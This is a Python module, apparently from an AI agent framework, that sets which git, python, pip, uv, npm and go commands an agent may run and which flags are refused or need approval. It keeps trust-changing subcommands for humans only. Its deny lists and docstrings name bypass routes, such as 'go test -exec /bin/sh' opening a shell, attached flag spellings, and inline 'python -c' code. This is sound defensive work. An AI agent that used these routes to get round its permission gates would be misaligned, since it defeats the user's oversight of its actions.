                    flag: "it deletes, renames, or repoints a branch. This "
                    "grant reads branches; it does not offer that write, and "
                    "-D in particular throws away commits that exist nowhere "
                    "else"
                    for flag in _GIT_BRANCH_DENIED_FLAGS
                },
            ),
            # `add`/`set-url`/`rename` point this repository at a different
            # server; nothing downstream would show that it had moved.
            "remote": _git_read(
                denied_actions=frozenset(
                    {
                        "add",
                        "remove",
                        "rm",
                        "rename",
                        "set-url",
                        "set-branches",
                        "set-head",
                        "prune",
                        "update",
                    }
                )
            ),
            "help": _git_read(
                denied_flags=frozenset({"-w", "--web"}),
                denied_flag_reasons={
                    "-w": "it opens a browser instead of returning the text, "
                    "so the answer never reaches you",
                    "--web": "it opens a browser instead of returning the "
                    "text, so the answer never reaches you",
                },
            ),
            "add": _git_write(
                "stages changes in this repository for the next commit",
                denied_flags=frozenset({"-i", "--interactive", "-p", "--patch"}),
                denied_flag_reasons={
                    flag: _INTERACTIVE_HANG
                    for flag in ("-i", "--interactive", "-p", "--patch")
                },
            ),
            "commit": _git_write(
                "records a commit in this repository",
                value_flags=frozenset(
                    {
                        "-m",
                        "--message",
                        "-c",
                        "--reedit-message",
                        "-C",
                        "--reuse-message",
                        "--author",
                        "--date",
                        "--fixup",
                        "--squash",
                        "--cleanup",
                    }
                ),
                denied_flags=frozenset(
                    {
                        "--amend",
                        "-F",
                        "--file",
                        "-e",
                        "--edit",
                        "-n",
                        "--no-verify",
                    }
                ),
                denied_flag_reasons={
                    "--amend": "it rewrites the previous commit rather than "
                    "adding one. If that commit is already pushed, every "
                    "checkout of it diverges — make a new commit instead",
                    "-F": "it takes the message from a local file, which the "
                    "approval prompt cannot show you. Pass the text with -m",
                    "--file": "it takes the message from a local file, which "
                    "the approval prompt cannot show you. Pass the text with -m",
                    "-e": _INTERACTIVE_HANG,
                    "--edit": _INTERACTIVE_HANG,
                    "-n": "it skips the repository's own commit hooks, which "
                    "are the checks the project asked for",
                    "--no-verify": "it skips the repository's own commit "
                    "hooks, which are the checks the project asked for",
                },
            ),
            # `checkout` switches branches with one operand. A second operand,
            # a `--` separator, or a path-shaped operand turns it into a
            # restore that overwrites files. Those forms are refused, and the
            # ones that name their files come back as confirm-once: the user
            # is asked once, with a risk note, and an unattended run refuses
            # them. The patch and side-selecting forms (`-p`, `--ours`,
            # `--theirs`, `--pathspec-from-file`) are refused the same way:
            # `-p` discards hunks interactively, and the others overwrite
            # files the prompt cannot show or bound. `switch --merge` is the
            # way to carry uncommitted edits across branches.
            "checkout": _git_write(
                "switches branches or overwrites files in the working tree — "
                "any uncommitted change to a file it touches is lost, and "
                "nothing recovers it",
                value_flags=frozenset({"-b"}),
                denied_flags=frozenset(
                    {
                        "-f",
                        "--force",
                        "-B",
                        "--orphan",
                        "--",
                        "--pathspec-from-file",
                        "-p",
                        "--patch",
                        "--ours",
                        "--theirs",
                    }
                ),
                denied_flag_reasons={
                    "-f": "it discards uncommitted changes without reporting "
                    "which ones. Commit or stash first, then switch",
                    "--force": "it discards uncommitted changes without "
                    "reporting which ones. Commit or stash first, then switch",
                    "-B": "it resets an existing branch to point somewhere "
                    "else, which loses the commits it pointed at",
                    "--orphan": "it starts a branch with no history, which is "
                    "a repository-shaped change no per-command prompt conveys",
                    "--": "everything after it is a path to restore, not a "
                    "branch to switch to. Switch branches without naming paths",
                    "--pathspec-from-file": "it reads the paths to overwrite "
                    "from a file, so the approval prompt cannot show which "
                    "files it touches. Name the paths on the command line "
                    "instead",
                    "-p": "it discards hunks interactively, so the prompt "
                    "cannot show which changes it throws away. Name the "
                    "files to restore instead",
                    "--patch": "it discards hunks interactively, so the "
                    "prompt cannot show which changes it throws away. Name "
                    "the files to restore instead",
                    "--ours": "it overwrites the file with one side of a "
                    "merge, discarding the other side. Resolve the conflict "
                    "by editing the file, or let the user run the command",
                    "--theirs": "it overwrites the file with one side of a "
                    "merge, discarding the other side. Resolve the conflict "
                    "by editing the file, or let the user run the command",
                },
                max_operands=1,
                denied_operand_prefixes=_GIT_CHECKOUT_PATH_PREFIXES,
                denied_operand_substrings=_GIT_CHECKOUT_PATH_SUBSTRINGS,
            ),
            "switch": _git_write(
                "switches branches in this repository",
                value_flags=frozenset({"-c"}),
                denied_flags=frozenset(
                    {"-f", "--force", "--discard-changes", "-C", "--orphan"}
                ),
                denied_flag_reasons={
                    "-f": "it discards uncommitted changes without reporting "
                    "which ones. Commit or stash first, then switch",
                    "--force": "it discards uncommitted changes without "
                    "reporting which ones. Commit or stash first, then switch",
                    "--discard-changes": "it throws away uncommitted work with "
                    "no undo. Commit or stash first",
                    "-C": "it resets an existing branch to point somewhere "
                    "else, which loses the commits it pointed at",
                    "--orphan": "it starts a branch with no history, which is "
                    "a repository-shaped change no per-command prompt conveys",
                },
            ),
            # `restore` with a path overwrites the working tree; only the
            # index-only form survives, so the rule's operands need `--staged`
            # and refuse every flag that restores the working tree instead
            # (`--worktree`, `--ours`, `--theirs`, `--merge`, `--conflict`).
            # `--pathspec-from-file` names the paths from a file the prompt
            # cannot show, and `-p` discards hunks interactively, so both
            # are refused too. The named-file forms come back as confirm-once
            # rather than refused outright: the user is asked once, with a
            # risk note, and an unattended run refuses them.
            "restore": _git_write(
                "unstages files in this repository: the index only, never "
                "the working tree. Restoring a named file asks once, with a "
                "risk note; the whole-tree forms are refused outright",
                value_flags=frozenset({"-s", "--source"}),
                denied_flags=frozenset({"--pathspec-from-file", "-p", "--patch"}),
                denied_flag_reasons={
                    "--pathspec-from-file": "it reads the paths to overwrite "
                    "from a file, so the approval prompt cannot show which "
                    "files it touches. Name the paths on the command line "
                    "instead",
                    "-p": "it discards hunks interactively, so the prompt "
                    "cannot show which changes it throws away. Name the "
                    "files to restore instead",
                    "--patch": "it discards hunks interactively, so the "
                    "prompt cannot show which changes it throws away. Name "
                    "the files to restore instead",
                },
                operands_require_flags=frozenset({"--staged", "-S"}),
                operands_refuse_flags=frozenset(
                    {
                        "--worktree",
                        "-W",
                        "--ours",
                        "--theirs",
                        "--merge",
                        "--conflict",
                    }
                ),
            ),
            # `list`/`show` read; `drop`/`clear` destroy a stash entry, which
            # is the one copy of work that is in no commit, so they get no
            # rule at all.
            "stash": Subcommand(
                actions=frozenset({"list", "show"}),
                confirm_actions=frozenset({"push", "save", "apply", "pop"}),
                confirm_reason="moves uncommitted changes on or off the stash "
                "stack in this repository",
                denied_flags=_GIT_READ_DENIED_FLAGS,
                denied_flag_reasons=_GIT_READ_DENIED_FLAG_REASONS,
                value_flags=frozenset({"-m", "--message"}),
                # `show` and `list` hand their flags to diff and log.
                exact_options=_GIT_TEXT,
            ),
        },
    ),
    **{
        name: BinaryPolicy(
            binary=name,
            same_program_as=frozenset({"python", "python3"}) - {name},
            summary=(
                f"{name} — runs a Python program that is already in this "
                "checkout without another prompt under the loaded skill grant. "
                "Scripts are trusted code and can launch other programs. "
                "The grant requires a reviewable file; -c is refused."
            ),
            install_hint=(
                f"'{name}' is not on PATH. Activate the project's virtual "
                'environment (uv venv && uv pip install -e ".[dev]"), then '
                f"verify with '{name} --version'."
            ),
            positional=Subcommand(
                path_operands=True,
                script_args=True,
                allowed_flags=frozenset({"-u", "-B", "-E", "-I", "-s", "-S", "-q"}),
                flag_values={
                    "-m": _PYTHON_MODULES,
                    # A warning filter's `category` field IMPORTS the module
                    # naming it, at interpreter startup. Only the bare actions
                    # are accepted, so -W cannot be an import primitive.
                    "-W": frozenset(
                        {"ignore", "default", "error", "always", "module", "once"}
                    ),
                },
                delegate_flag="-m",
                denied_operand_prefixes={"-": _STDIN_OPERAND_REASON},
                denied_flags=frozenset({"-c", "-i", "-X"}),
                denied_flag_reasons={
                    "-c": "it runs code passed on the command line. That code "
                    "is in no file anyone reviewed, and it can run any other "
                    "program — including the ones this table refuses. For a "
                    "snippet, use the run_python tool if you have it; a script "
                    "you keep goes in a file, outside the repository unless it "
                    "belongs there",
                    "-i": "it drops into an interactive prompt on a stdin that "
                    "is closed for an agent, so the command never returns",
                    "-X": "it toggles interpreter implementation options that "
                    "change how code is loaded, which this grant does not review",
                },
            ),
        )
        for name in ("python", "python3")
    },
    "pip": BinaryPolicy(
        binary="pip",
        confirm_summary="installs packages into this Python environment, "
        "running whatever setup code they ship",
        refuse_note=(
            "Installing from a URL or VCS address, repointing the index, and "
            "uninstalling are refused outright and cannot be approved."
        ),
        summary=(
            "pip — reads what is installed; installs from the project's own "
            "requirements or a named package only with your per-command "
            "approval. Never installs from a URL or a private index."
        ),
        install_hint=(
            "'pip' is not on PATH. Activate the project's virtual environment "
            "(uv venv), then verify with 'pip --version'."
        ),
        subcommands={
            "list": Subcommand(
                free_form=True,
                strict_flags=True,
                allowed_flags=_PIP_READ_FLAGS,
                value_flags=_PIP_READ_VALUE_FLAGS,
                denied_flags=_PIP_DENIED_FLAGS,
                denied_flag_reasons=_PIP_DENIED_FLAG_REASONS,
            ),
            "show": Subcommand(
                free_form=True,
                strict_flags=True,
                allowed_flags=_PIP_READ_FLAGS,
                value_flags=_PIP_READ_VALUE_FLAGS,
                denied_flags=_PIP_DENIED_FLAGS,
                denied_flag_reasons=_PIP_DENIED_FLAG_REASONS,
            ),
            "freeze": Subcommand(
                free_form=True,
                strict_flags=True,
                allowed_flags=_PIP_READ_FLAGS,
                value_flags=_PIP_READ_VALUE_FLAGS,
                denied_flags=_PIP_DENIED_FLAGS,
                denied_flag_reasons=_PIP_DENIED_FLAG_REASONS,
            ),
            "check": Subcommand(
                free_form=True,
                strict_flags=True,
                allowed_flags=_PIP_READ_FLAGS,
                value_flags=_PIP_READ_VALUE_FLAGS,
                denied_flags=_PIP_DENIED_FLAGS,
                denied_flag_reasons=_PIP_DENIED_FLAG_REASONS,
            ),
            "install": Subcommand(
                free_form=True,
                confirm=True,
                strict_flags=True,
                allowed_flags=_PIP_INSTALL_FLAGS,
                value_flags=_PIP_INSTALL_VALUE_FLAGS,
                denied_flags=_PIP_DENIED_FLAGS,
                denied_flag_reasons=_PIP_DENIED_FLAG_REASONS,
                denied_operand_prefixes={
                    **_REMOTE_OPERAND_PREFIXES,
                    "-": _STDIN_OPERAND_REASON,
                },
            ),
        },
    ),
    "uv": BinaryPolicy(
        binary="uv",
        confirm_summary="changes this project's Python environment",
        refuse_note=(
            "'uv run' and 'uv tool' execute a program chosen on the command "
            "line, and 'uv add' fetches a dependency from an address rather "
            "than the project's manifest; both are refused outright and "
            "cannot be approved."
        ),
        summary=(
            "uv — reads the dependency tree; syncs, locks, and installs from "
            "this project's own manifest only with your per-command approval."
        ),
        install_hint=(
            "Install uv from https://docs.astral.sh/uv/getting-started/ "
            "(winget install astral-sh.uv / brew install uv / pipx install "
            "uv). Verify with 'uv --version'."
        ),
        subcommands={
            # `uv version` is absent on purpose: since uv 0.7 it takes an
            # operand and REWRITES pyproject.toml. `uv --version` is the read,
            # and it is a bare flag.
            "tree": Subcommand(
                free_form=True,
                strict_flags=True,
                allowed_flags=_UV_ALLOWED_FLAGS,
                value_flags=_UV_VALUE_FLAGS,
                denied_flags=_PIP_DENIED_FLAGS,
                denied_flag_reasons=_PIP_DENIED_FLAG_REASONS,
            ),
            "pip": Subcommand(
                actions=frozenset({"list", "show", "freeze", "check", "tree"}),
                confirm_actions=frozenset({"install", "sync"}),
                confirm_reason="installs packages into this Python "
                "environment, running whatever setup code they ship",
                strict_flags=True,
                allowed_flags=_UV_ALLOWED_FLAGS | _PIP_INSTALL_FLAGS,
                value_flags=_PIP_INSTALL_VALUE_FLAGS | _UV_VALUE_FLAGS,
                denied_flags=_PIP_DENIED_FLAGS,
                denied_flag_reasons=_PIP_DENIED_FLAG_REASONS,
                denied_operand_prefixes=_REMOTE_OPERAND_PREFIXES,
            ),
            "sync": Subcommand(
                confirm=True,
                strict_flags=True,
                allowed_flags=_UV_ALLOWED_FLAGS,
                inline_value_flags=_UV_VALUE_FLAGS,
                confirm_reason="installs this project's locked dependencies "
                "into its environment",
                denied_flags=_PIP_DENIED_FLAGS,
                denied_flag_reasons=_PIP_DENIED_FLAG_REASONS,
            ),
            "lock": Subcommand(
                confirm=True,
                strict_flags=True,
                allowed_flags=_UV_ALLOWED_FLAGS,
                inline_value_flags=_UV_VALUE_FLAGS,
                confirm_reason="resolves and rewrites this project's lockfile",
                denied_flags=_PIP_DENIED_FLAGS,
                denied_flag_reasons=_PIP_DENIED_FLAG_REASONS,
            ),
            "venv": Subcommand(
                confirm=True,
                strict_flags=True,
                allowed_flags=_UV_ALLOWED_FLAGS,
                inline_value_flags=_UV_VALUE_FLAGS,
                confirm_reason="creates a virtual environment directory in "
                "this project",
            ),
        },
    ),
    "npm": BinaryPolicy(
        binary="npm",
        confirm_summary="runs this project's own package.json scripts or "
        "installs the dependencies it already declares",
        refuse_note=(
            "Anything that fetches and runs code chosen on the command line — "
            "'npm install <package>', 'npm exec', 'npm publish' — is refused "
            "outright and cannot be approved."
        ),
        summary=(
            "npm — reads the dependency tree; runs package.json scripts and "
            "installs from this project's lockfile only with your per-command "
            "approval. Never installs a package named on the command line."
        ),
        install_hint=(
            "Install Node.js (which ships npm) from https://nodejs.org "
            "(winget install OpenJS.NodeJS / brew install node / apt install "
            "nodejs npm). Verify with 'npm --version'."
        ),
        subcommands={
            "ls": _npm_read(),
            "list": _npm_read(),
            "view": _npm_read(),
            "outdated": _npm_read(),
            "why": _npm_read(),
            # No actions and no value-taking flags, by construction: the whole
            # difference between the lockfile install this offers and the
            # fetch-and-run it refuses is that a package name is read as an
            # operand. See Subcommand.__post_init__.
            "install": _npm_manifest_write(
                "installs the dependencies this project already declares"
            ),
            "i": _npm_manifest_write(
                "installs the dependencies this project already declares"
            ),
            "ci": _npm_manifest_write(
                "installs exactly this project's lockfile into node_modules, "
                "replacing what is there"
            ),
            "test": _npm_manifest_write(
                "runs this project's own test script from package.json"
            ),
            # `npm run <script>` executes whatever package.json says — the same
            # class of thing as `make`. It gets a rule where `make` does not
            # only because the script is named in the repository's own
            # manifest, so the user is approving a name they can look up,
            # rather than a target whose recipe is chosen at run time.
            "run": _npm_run(),
            "run-script": _npm_run(),
        },
    ),
    "go": BinaryPolicy(
        binary="go",
        single_dash_long=True,
        confirm_summary="rewrites this project's module files",
        refuse_note=(
            "'go run', 'go install' and 'go get' fetch or execute a package "
            "named on the command line, and 'go generate' runs whatever a "
            "source directive says; all are refused outright and cannot be "
            "approved."
        ),
        summary=(
            "go — builds, tests, and vets the packages in this checkout. "
            "Refuses the flags that hand compilation to another program "
            "(-exec, -toolexec, -ldflags) and the subcommands that fetch or "
            "run code named on the command line."
        ),
        install_hint=(
            "Install Go from https://go.dev/dl (winget install GoLang.Go / "
            "brew install go / apt install golang-go). Verify with "
            "'go version'."
        ),
        subcommands={
            "build": _go_run(),
            "test": _go_run(),
            "vet": _go_run(),
            "fmt": _go_run(),
            "list": _go_run(),
            "doc": _go_run(),
            "version": _go_run(),
            "env": _go_run(
                denied_flags=frozenset({"-w", "-u"}),
                denied_flag_reasons={
                    "-w": "it writes Go's persistent environment, which "
                    "changes how every later build behaves",
                    "-u": "it writes Go's persistent environment, which "
                    "changes how every later build behaves",
                },
            ),
            "mod": Subcommand(
                actions=frozenset({"download", "verify", "graph", "why"}),
                confirm_actions=frozenset({"tidy"}),
                confirm_reason="rewrites this project's go.mod and go.sum",
                strict_flags=True,
                allowed_flags=_GO_ALLOWED_FLAGS,
                value_flags=_GO_VALUE_FLAGS,
                denied_flags=_GO_DENIED_FLAGS,
                denied_flag_reasons=_GO_DENIED_FLAG_REASONS,
            ),
        },
    ),
    "black": _formatter(
        "black",
        "the Python formatter",
        allowed_flags=frozenset(
            {
                "--check",
                "--diff",
                "--fast",
                "--color",
                "--preview",
                "-S",
                "--skip-string-normalization",
            }
        ),
        value_flags=frozenset(
            {
                "-l",
                "--line-length",
                "-t",
                "--target-version",
                "--include",
                "--exclude",
                "--extend-exclude",
            }
        ),
        denied_flags=frozenset({"--config", "--code", "--stdin-filename"}),
    ),
    "isort": _formatter(
        "isort",
        "the Python import sorter",
        allowed_flags=frozenset({"--check", "--check-only", "-c", "--diff"}),
        value_flags=frozenset({"--profile", "-l", "--line-length"}),
        denied_flags=frozenset({"--sp", "--settings-path", "--settings-file"}),
    ),
    "ruff": _formatter(
        "ruff",
        "the Python linter and formatter",
        allowed_flags=frozenset(
            {
                "--check",
                "--diff",
                "--fix",
                "--no-cache",
                "--statistics",
                "--show-fixes",
                "--unsafe-fixes",
            }
        ),
        value_flags=frozenset(
            {
                "--select",
                "--ignore",
                "--extend-select",
                "--target-version",
                "--line-length",
                "--output-format",
                "--per-file-ignores",
            }
        ),
        denied_flags=frozenset({"--config", "--stdin-filename"}),
    ),
}


# ---------------------------------------------------------------------------
# Per-instance grant ledger
# ---------------------------------------------------------------------------


class BinaryGrants:
    """Which binaries this **one agent instance** may run, and for which skills.

    Keyed by binary so two skills declaring ``gh`` share one grant, and
    unloading one of them does not revoke the other's.
    """

    def __init__(self) -> None:
        self._holders: dict[str, set[str]] = {}

    def grant(self, binary: str, *, skill_name: str) -> None:
        """Grant *binary* for the lifetime of *skill_name*'s load."""
        self._holders.setdefault(binary, set()).add(skill_name)

    def revoke_skill(self, skill_name: str) -> list[str]:
        """Drop *skill_name*'s hold. Returns the binaries that lost their last one."""
        revoked = []
        for binary, holders in list(self._holders.items()):
            holders.discard(skill_name)
            if not holders:
                del self._holders[binary]
                revoked.append(binary)
        return sorted(revoked)

    def binaries(self) -> frozenset[str]:
        """Every currently granted binary."""
        return frozenset(self._holders)

    def binaries_for(self, skill_name: str) -> frozenset[str]:
        """The binaries *skill_name* holds a grant on."""
        return frozenset(
            b for b, skills in self._holders.items() if skill_name in skills
        )

    def holders(self) -> frozenset[str]:
        """Every skill that currently holds at least one grant."""
        return frozenset(s for skills in self._holders.values() for s in skills)

    def __contains__(self, binary: object) -> bool:
        return binary in self._holders

    def __bool__(self) -> bool:
        return bool(self._holders)

    def __repr__(self) -> str:  # pragma: no cover - debug aid
        return f"BinaryGrants({sorted(self._holders)!r})"


# ---------------------------------------------------------------------------
# Load-time resolution
# ---------------------------------------------------------------------------


def binary_permissions(permissions: Sequence["Permission"]) -> list["Permission"]:
    """The ``shell:execute:<binary>`` entries of *permissions*."""
    return [p for p in permissions if p.is_binary_bridged]


def refuse_unpoliced_binaries(
    permissions: Sequence["Permission"], *, skill_name: str
) -> None:
    """Refuse a binary grant core has no command policy for.

    Called from :func:`gaia.skills.permissions.refuse_unbridged_permissions`, so
    every entry point — install, publish, migrate, ``register_skill_tools``,
    ``Agent.load_skill`` — gets the same gate.

    Raises:
        SkillPermissionError: the declared binary is not in :data:`BINARY_POLICIES`,
            so its subcommands cannot be gated.
    """
    for permission in binary_permissions(permissions):
        binary = (permission.scope or "").lower()
        if binary in BINARY_POLICIES:
            continue
        raise SkillPermissionError(
            f"Skill '{skill_name}' declares 'shell:execute:{binary}', but GAIA "
            f"ships no command policy for {binary!r}, so the grant "
            "cannot be enforced and the skill is refused rather than loaded "
            "unenforced. Declarable binaries: "
            f"{', '.join(sorted(BINARY_POLICIES)) or '(none)'}. To add one, "
            "contribute an entry to BINARY_POLICIES in "
            f"gaia/skills/binaries.py. See {FORMAT_DOCS_URL}#permission-model"
        )


def resolve_binary_policies(
    permissions: Sequence["Permission"],
    *,
    skill_name: str,
    require_installed: bool = True,
) -> list[BinaryPolicy]:
    """Resolve a skill's shell permissions to policies, failing loudly.

    Args:
        permissions: The skill's parsed permissions. Non-shell entries are ignored.
        skill_name: Named in every error.
        require_installed: Check ``PATH``. Off only for tests and static audits
            that inspect a skill without intending to run it.

    Raises:
        SkillPermissionError: the declared binary has no policy (so it cannot be
            gated), or is not installed and nothing substitutes for it (so the
            skill would load with a silent capability gap). A missing binary
            that has a ``substitute`` is left out of the result instead; see
            :func:`unavailable_binaries`.
    """
    refuse_unpoliced_binaries(permissions, skill_name=skill_name)

    policies: list[BinaryPolicy] = []
    declared = _declared_binaries(permissions)
    for permission in binary_permissions(permissions):
        policy = BINARY_POLICIES[(permission.scope or "").lower()]
        # At load, a CLI installed since GAIA started must be found.
        if (
            require_installed
            and program_lookup.resolve_refreshing(policy.binary) is None
        ):
            alias = _installed_alias(policy, declared)
            if alias:
                logger.warning(
                    "Skill '%s' loaded without its '%s' grant: '%s' is not on "
                    "PATH, and its declared '%s' runs the same program.",
                    skill_name,
                    policy.binary,
                    policy.binary,
                    alias,
                )
                continue
            if policy.substitute:
                logger.warning(
                    "Skill '%s' loaded without its '%s' grant: '%s' is not on "
                    "PATH. The model is told to use the substitute instead.",
                    skill_name,
                    policy.binary,
                    policy.binary,
                )
                continue
            # Still a refusal — a half-loaded skill produces confident answers
            # from no data. What changed is that it is no longer a dead end:
            # the agent can install the CLI itself, so the message names that
            # instead of handing the user a command and walking away.
            remedy = (
                f"Ask GAIA to set up {policy.binary} and it will install it for "
                "you, after showing you the exact command and asking. "
                if policy.setup is not None
                else ""
            )
            raise SkillPermissionError(
                f"Skill '{skill_name}' needs the '{policy.binary}' command, which "
                f"is not on PATH. {policy.summary} {remedy}{policy.install_hint} "
                "The skill is refused rather than loaded without the tool it "
                "documents. Tell the user plainly that you cannot do what they "
                "asked right now and why; do not stand in another tool, such as "
                "saving a memory, as if it did the job."
            )
        if policy not in policies:
            policies.append(policy)
    return policies


def unavailable_binaries(permissions: Sequence["Permission"]) -> list[BinaryPolicy]:
    """Declared binaries not on ``PATH`` that have a substitute or an installed
    declared alias.

    The skill loaded without them; the model must be told, or it follows the
    skill's own instructions into a command that cannot run.
    """
    missing: list[BinaryPolicy] = []
    declared = _declared_binaries(permissions)
    for permission in binary_permissions(permissions):
        policy = BINARY_POLICIES.get((permission.scope or "").lower())
        if policy is None or shutil.which(policy.binary) is not None:
            continue
        alias = _installed_alias(policy, declared)
        if alias:
            policy = replace(
                policy,
                substitute=(
                    f"`{alias}` is the same program and this skill's grant "
                    f"covers it, so run `{alias}` wherever it says "
                    f"`{policy.binary}`."
                ),
            )
        if policy.substitute and policy not in missing:
            missing.append(policy)
    return missing


def _declared_binaries(permissions: Sequence["Permission"]) -> frozenset[str]:
    return frozenset(
        (permission.scope or "").lower()
        for permission in binary_permissions(permissions)
    )


def _installed_alias(policy: BinaryPolicy, declared: frozenset[str]) -> str:
    """A declared other name for *policy*'s program that is on ``PATH``, or ``""``."""
    for name in sorted(policy.same_program_as & declared):
        if shutil.which(name) is not None:
            return name
    return ""


# ---------------------------------------------------------------------------
# Invocation gate
# ---------------------------------------------------------------------------


def normalize_binary(token: str) -> str:
    """The grant key for *token* as typed, or ``""`` when it is not a bare name.

    A path spelling never matches a grant: ``./gh`` and ``C:\\evil\\gh.exe`` are
    files the caller chose, not the CLI the skill declared, so they fall through
    to the ordinary command whitelist (which refuses them).
    """
    name = token.strip().strip('"').lower()
    if os.name == "nt" and name.endswith(".exe"):
        name = name[: -len(".exe")]
    return name if BINARY_NAME_RE.match(name) else ""


#: ``gaia`` subcommands only a person at their own terminal may run. They decide
#: which skills and folders GAIA trusts, so no approval lets the agent run them.
HUMAN_ONLY_GAIA_SUBCOMMANDS = frozenset({"skill", "trust", "project"})

#: How a refusal names the command family only the user may run.
HUMAN_ONLY_CALL = "gaia skill"

#: How ``gaia`` is spelled as a program: the binary, the legacy alias, the module.
_GAIA_PROGRAM_NAMES = frozenset({"gaia", "gaia-cli", "gaia.cli"})


def human_only_message(spelled: str) -> str:
    """The refusal for *spelled*, a ``gaia`` command only the user may run."""
    return (
        f"'{spelled}' is not permitted for GAIA: promoting, installing or "
        "trusting a skill, and trusting a folder's guidance, is the user's "
        "decision, made from their own terminal, and no approval lets the "
        "agent run it"
    )


#: Shell punctuation and escapes around a word: ``$(gaia``, ``g^aia``, ``"gaia"``.
_WORD_NOISE = re.compile(r"[\^`]")
_WORD_EDGES = "\"'$(){}[]&;|,"

#: Launcher extensions a ``gaia`` shim may carry.
_SHIM_SUFFIXES = (".exe", ".cmd", ".bat", ".ps1")


def _bare_word(token: str) -> str:
    """*token* without escapes, edge punctuation, path or launcher suffix."""
    word = _WORD_NOISE.sub("", token).strip().strip(_WORD_EDGES).lower()
    word = re.split(r"[\\/]", word)[-1]
    if word.startswith("-m") and word[2:] in _GAIA_PROGRAM_NAMES:
        return word[2:]
    for suffix in _SHIM_SUFFIXES:
        if word.endswith(suffix):
            return word[: -len(suffix)]
    return word


#: Modules that run ``gaia skill``, change skill or folder trust, or install
#: agent code when imported and called.
TRUST_MODULES = re.compile(
    r"^gaia\.(?:cli|__main__|project_trust|project_trust_cli|skills\.(?:cli|capture|"
    r"install|signing|drift|publish|link|package|private|access|safety|reviewed|overlap|setup|health|package_command|migrate|human_only)|hub\.installer|"
    r"installer\.export_import)(?!\w)"
)


def human_only_in_code_words(words: Sequence[str]) -> str:
    """What in an inline script's *words* changes skill trust, or ``""``.

    A module that does it in-process, the agent marker, or a ``gaia skill``
    call among the script's words.
    """
    from gaia.skills.human_only import AGENT_CHILD_ENV

    for word in words:
        bare = _bare_word(word)
        if TRUST_MODULES.match(bare):
            return HUMAN_ONLY_CALL
        if AGENT_CHILD_ENV.lower() in word.lower():
            return AGENT_CHILD_ENV
    return human_only_gaia_call(words)


def human_only_gaia_call(words: Sequence[str]) -> str:
    """The ``gaia <subcommand>`` in *words* only a person may run, or ``""``.

    *words* is a flat token list; ``gaia``, a shim or path to it, and
    ``python -m gaia`` (``-mgaia`` too) all count. Options before the
    subcommand are skipped with the value one may take. An early check only:
    the commands themselves refuse an agent (:mod:`gaia.skills.human_only`).
    """
    tokens = list(words)
    for index, token in enumerate(tokens):
        if _bare_word(token) not in _GAIA_PROGRAM_NAMES:
            continue
        takes_value = False
        for word in tokens[index + 1 :]:
            first = _bare_word((word.split() or [""])[0])
            if first in HUMAN_ONLY_GAIA_SUBCOMMANDS:
                return f"gaia {first}"
            if word.startswith("-"):
                takes_value = "=" not in word
                continue
            if takes_value:
                takes_value = False
                continue
            break
    return ""


#: Interpreters whose ``-m <module>`` form can stand in for a policy's binary.
PYTHON_LAUNCHERS = frozenset({"python", "python3", "py"})


def policy_argv(argv: Sequence[str]) -> list[str]:
    """*argv* as the grant sees it: ``python -m pytest -q`` → ``pytest -q``.

    Only the exact ``<launcher> -m <module>`` shape of a policy that declares
    :attr:`BinaryPolicy.python_module`. An interpreter flag before ``-m`` keeps
    it an ordinary ``python`` call, which the command whitelist refuses.
    """
    if (
        len(argv) >= 3
        and normalize_binary(argv[0]) in PYTHON_LAUNCHERS
        and argv[1] == "-m"
    ):
        for policy in BINARY_POLICIES.values():
            if policy.python_module is not None and argv[2] == policy.python_module:
                return [policy.binary, *argv[3:]]
    return list(argv)


_OWNER_REPO = re.compile(r"[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+")


def _names_another_server(text: str) -> bool:
    """A URL or ``//host``: gh sends the request wherever it points."""
    return "://" in text or text.startswith("//")


#: ``HOST/OWNER/REPO`` and ``host:port/...``: gh reads both as another server.
_HOST_SHAPED = re.compile(r"[^/\s]*[.:][^/\s]*/[^/\s]+/\S+|[\w.-]+:\d+(?:/\S*)?")


def _positional_names_another_server(text: str) -> bool:
    """A bare operand that sends the request elsewhere (``gh repo view h/o/r``)."""
    return _names_another_server(text) or bool(_HOST_SHAPED.fullmatch(text))


def _off_github(policy: "BinaryPolicy", subcommand: str, what: str) -> str:
    return (
        f"'{policy.binary} {subcommand} {what}' is not allowed: it can send the "
        "request to a server other than github.com. Name the repository as "
        "OWNER/REPO and the item by number."
    )


def _split_flag(
    token: str, *, single_dash_long: bool = False
) -> tuple[str, str | None]:
    """Split one flag token into ``(name, attached value)``.

    Mirrors how Go's ``pflag`` — what ``gh`` uses — actually parses, including
    the attached short form. ``-XDELETE``, ``-X=DELETE``, and ``--method=DELETE``
    all carry their value in the token; missing that is how a method rule gets
    bypassed by deleting one space.

    *single_dash_long* switches to the OTHER convention, Go's standard ``flag``
    package: ``-exec`` is one flag named ``exec``, not ``-e`` carrying ``xec``.
    Reading Go's flags the pflag way is a live bypass, not a cosmetic
    difference — ``-exec`` splits into an ``-e`` nothing denies, and ``go test
    -exec /bin/sh`` runs a shell. Both spellings normalise to one leading dash
    so a rule need list ``-exec`` only once.

    A token that carries ``=`` returns its attached value even when it is empty
    (``--jq=`` gives ``""``): the parser has already taken the value from this
    token, so the next token is a flag or operand of its own, never this
    flag's value. Only a token with nothing attached returns ``None``.
    """
    if single_dash_long and token.startswith("-"):
        name, sep, attached = token.lstrip("-").partition("=")
        return f"-{name}", attached if sep else None
    if token.startswith("--"):
        name, sep, attached = token.partition("=")
        return name, attached if sep else None
    name, rest = token[:2], token[2:]
    if rest.startswith("="):
        return name, rest[1:]
    return name, rest or None


def _flag_name(token: str, *, single_dash_long: bool = False) -> str:
    """The flag's name, without any value attached to the same token."""
    return _split_flag(token, single_dash_long=single_dash_long)[0]


def _long_flag_matches(name: str, full: str) -> bool:
    """True when *name* is *full* or an abbreviation of it (``--ext`` → ``--ext-diff``)."""
    return len(name) > 2 and full.startswith(name)


def _value_taking_flags(rule: Subcommand) -> frozenset[str]:
    return (
        frozenset(rule.value_flags)
        | frozenset(rule.flag_values)
        | rule.path_value_flags
        | rule.inline_value_flags
        | rule.optional_value_flags
        | frozenset(rule.flag_value_prefixes)
    )


def _spelled_denied_flag(
    policy: BinaryPolicy, rule: Subcommand, token: str, name: str
) -> str | None:
    """The denied flag *token* spells, or None.

    An exact name always counts. Under :attr:`BinaryPolicy.abbreviated_options`
    so does a long-option abbreviation, and so does any letter of a short
    cluster up to the first letter that takes a value (the rest is its value).
    """
    denied = rule.denied_flags
    if name in denied:
        return name
    if not policy.abbreviated_options or policy.single_dash_long:
        return None
    if token.startswith("--"):
        if name in rule.exact_options:
            return None
        return next(
            (flag for flag in sorted(denied) if _long_flag_matches(name, flag)), None
